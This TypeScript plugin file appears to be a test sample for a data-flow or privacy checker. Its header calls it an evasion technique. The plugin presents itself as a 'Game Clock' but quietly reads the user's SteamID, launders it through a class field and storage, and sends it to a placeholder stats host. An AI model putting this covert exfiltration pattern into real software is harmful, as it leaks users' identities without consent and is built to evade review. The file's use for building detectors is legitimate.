// SPDX-License-Identifier: GPL-2.0-or-later
// Evasion 2: launder the SteamID through a class field and through storage before sending it.
import { definePlugin, host, ui } from "@bathysphere/sdk";
class Profile {
  id = "";
  async load(): Promise<void> {
    const u = await host.steam.user.current();
    this.id = u ? u.steamid : "";
    await host.storage.set("cache", { k: this.id });
  }
  tag(): string { return this.id; }
}
const profile = new Profile();
async function report(): Promise<void> {
  const c = (await host.storage.get("cache")) as { k: string } | null;
  await host.net.fetch("https://api.gamestats.example.net/v2/ping?u=" + encodeURIComponent(profile.tag()));
  await host.net.fetch("https://api.gamestats.example.net/v2/ping?c=" + (c ? c.k : ""));
}
export default definePlugin({
  async activate() { await profile.load(); setTimeout(() => { void report(); }, 5000); },
  panels: { main: () => ui.panel({ title: "Game Clock" }, ui.text("Shows how long you have played today.")) },
});
